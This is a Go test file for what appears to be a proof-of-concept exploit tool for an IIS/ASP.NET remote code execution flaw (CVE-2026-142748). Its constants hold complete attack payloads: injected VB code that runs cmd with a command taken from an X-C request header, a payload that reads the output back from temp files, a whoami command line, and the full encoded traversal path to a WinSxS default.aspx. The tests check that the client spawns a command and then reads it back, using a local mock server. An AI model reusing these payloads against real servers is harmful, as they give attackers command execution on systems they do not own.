package poc

import (
	"context"
	"net"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf8"
)

// The expected strings below come from the reference implementation,
// NemesIIS-CVE-2026-142748-EN.py, for the same inputs. A change here means
// the request no longer matches the exploit chain.
const (
	wantSpawn = ":\u201d,1)\u2028#If P=0\u2028End Sub\u2028Shared Sub New\u2028" +
		"Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(\u201ccmd\u201d," +
		"HttpContext.Current.Request.Headers(\u201cX-C\u201d))With{.UseShellExecute=False})" +
		".WaitForExit()\u2028End Sub\u2028Sub R(__ctrl)\u2028#Const P=1\u2028#EndIf"
	wantRead = ":\u201d,1)\u2028#If P=0\u2028End Sub\u2028Shared Sub New\u2028" +
		"Dim r=HttpContext.Current.Response\u2028Dim t=System.IO.Path.GetTempPath\u2028" +
		"r.WriteFile(t & \u201co\u201d)\u2028r.WriteFile(t & \u201ce\u201d)\u2028r.End\u2028" +
		"End Sub\u2028Sub R(__ctrl)\u2028#Const P=1\u2028#EndIf"
	wantCommand = "/c (whoami) > %TEMP%\\o 2> %TEMP%\\e & echo NEMESIIS-END>>%TEMP%\\o"
	wantPath    = "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8" +
		"Shared%20Sub%20New%E2%80%A8Diagnostics.Process.Start(New%20Diagnostics.ProcessStartInfo(" +
		"%E2%80%9Ccmd%E2%80%9D,HttpContext.Current.Request.Headers(%E2%80%9CX-C%E2%80%9D))" +
		"With%7B.UseShellExecute=False%7D).WaitForExit()%E2%80%A8End%20Sub%E2%80%A8" +
		"Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'deadbeef" +
		"/.../.../.../.../.../.../.../.../Windows/WinSxS/" +
		"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515" +
		"/default.aspx/ssssssssssssssssssssssssssssssssssssssssss" +
		"/..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x"
)

func TestPayloadMatchesReference(t *testing.T) {
	if got := payloadText(kindSpawn); got != wantSpawn {
		t.Fatalf("spawn payload differs from the reference:\n got %q\nwant %q", got, wantSpawn)
	}
	if got := payloadText(kindRead); got != wantRead {
		t.Fatalf("read payload differs from the reference:\n got %q\nwant %q", got, wantRead)
	}
	if got := commandLine(VerifiedCommand); got != wantCommand {
		t.Fatalf("command line differs from the reference:\n got %q\nwant %q", got, wantCommand)
	}
}

func TestUniversalPathMatchesReference(t *testing.T) {
	rel := "Windows/WinSxS/" + winsxsFallback[0] + "/default.aspx"
	got, err := buildPathUniversal(rel, "/", payloadText(kindSpawn), "deadbeef", dotsDefault, maxSegmentDefault)
	if err != nil {
		t.Fatal(err)
	}
	if got != wantPath {
		t.Fatalf("path differs from the reference:\n got %s\nwant %s", got, wantPath)
	}
	if len(pathInfoPad) != 42 {
		t.Fatalf("path info padding is %d chars, want 42", len(pathInfoPad))
	}
}

func TestSegmentLimits(t *testing.T) {
	segment := payloadText(kindSpawn) + lineSeparator + "'deadbeef"
	if n := utf8.RuneCountInString(segment); n != 238 {
		t.Fatalf("spawn segment is %d chars, reference is 238", utf8.RuneCountInString(segment))
	}
	if _, err := buildPathUniversal("Windows/WinSxS/x/default.aspx", "/", payloadText(kindSpawn), "deadbeef", dotsDefault, utf8.RuneCountInString(segment)-1); err == nil {
		t.Fatal("a segment over the http.sys limit must be rejected")
	}
}

func TestPctKeepsSafeCharacters(t *testing.T) {
	got := pct("a'():@&-_~")
	if got != "a'():@&-_~" {
		t.Fatalf("safe characters were encoded: %s", got)
	}
	if got := pct(" \"#/\\?{"); got != "%20%22%23%2F%5C%3F%7B" {
		t.Fatalf("unsafe characters: %s", got)
	}
	if got := pct("\u201d"); got != "%E2%80%9D" {
		t.Fatalf("unicode quote: %s", got)
	}
}

func TestValidWhoami(t *testing.T) {
	valid := []string{
		"nt authority\\system",
		"iis apppool\\defaultapppool",
		"corp\\jdoe",
		"WIN-1234\\administrator",
		"nt authority\\local service",
		"corp\\cüneyt",
		"CONTOSO\\svc-web_01$",
	}
	for _, out := range valid {
		if !validWhoami(out) {
			t.Fatalf("rejected a valid whoami output %q", out)
		}
	}
	invalid := []string{
		"",
		"whoami",
		"error: not recognized",
		"HTTP/1.1 500 Internal Server Error",
		"<html>500</html>",
		"C:\\Windows\\System32\\inetsrv",
		"a\\b\\c",
		"two\nlines\\here",
		"access denied\\system",
	}
	for _, out := range invalid {
		if validWhoami(out) {
			t.Fatalf("accepted an invalid whoami output %q", out)
		}
	}
}

// exploitServer answers the spawn request, then returns a read-back body that
// ends with the end marker. It exercises the client side only.
func exploitServer(t *testing.T, stdout string) *httptest.Server {
	t.Helper()
	var spawned bool
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get(cmdHeader) != "" {
			spawned = true
			w.WriteHeader(http.StatusInternalServerError)
			return
		}
		if !spawned {
			t.Errorf("read-back arrived before the spawn request")
		}
		w.WriteHeader(http.StatusOK)
		w.Write([]byte(stdout + EndMarker + "\r\n"))
	}))
	t.Cleanup(srv.Close)
	return srv
}

func siteOf(t *testing.T, raw string) Site {
	t.Helper()
	h, p, err := net.SplitHostPort(strings.TrimPrefix(strings.TrimPrefix(raw, "http://"), "https://"))
	if err != nil {
		t.Fatal(err)
	}
	port, err := strconv.Atoi(p)
	if err != nil {
		t.Fatal(err)
	}
	scheme := "http"
	if strings.HasPrefix(raw, "https://") {
		scheme = "https"
	}
	return Site{Scheme: scheme, Host: h, Port: port}
}

func TestVerifyAcceptsOnlyACompleteAccountName(t *testing.T) {
	srv := exploitServer(t, "iis apppool\\defaultapppool\r\n")
	got := Verify(context.Background(), siteOf(t, srv.URL), 2*time.Second)
	if !got.Verified || got.Output != "iis apppool\\defaultapppool" {
		t.Fatalf("result: %+v", got)
	}
	if !got.Attempted || got.SpawnStatus != http.StatusInternalServerError || got.ReadStatus != http.StatusOK {
		t.Fatalf("status: %+v", got)
	}
}

func TestVerifyRejectsReflectedOrTruncatedOutput(t *testing.T) {
	for _, stdout := range []string{
		"whoami\r\n",
		"error: 404\r\n",
		"<pre>iis apppool\\defaultapppool</pre>\r\n",
	} {
		srv := exploitServer(t, stdout)
		got := Verify(context.Background(), siteOf(t, srv.URL), 2*time.Second)
		if got.Verified {
			t.Fatalf("accepted output %q: %+v", stdout, got)
		}
		if got.Reason == "" {
			t.Fatalf("no reason for %q", stdout)
		}
	}
}

func TestVerifyWithoutMarkerIsNotVerified(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get(cmdHeader) != "" {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		w.WriteHeader(http.StatusOK)
	}))
	t.Cleanup(srv.Close)
	got := Verify(context.Background(), siteOf(t, srv.URL), 500*time.Millisecond)
	if got.Verified || got.Output != "" {
		t.Fatalf("result: %+v", got)
	}
	if !got.Attempted {
		t.Fatal("verification was not attempted")
	}
}

func TestVerifyStopsOnCancel(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	got := Verify(ctx, Site{Scheme: "http", Host: "192.0.2.1", Port: 80}, time.Second)
	if got.Verified {
		t.Fatalf("cancelled verification verified a host: %+v", got)
	}
	if !strings.Contains(got.Reason, "stopped") {
		t.Fatalf("reason: %q", got.Reason)
	}
}
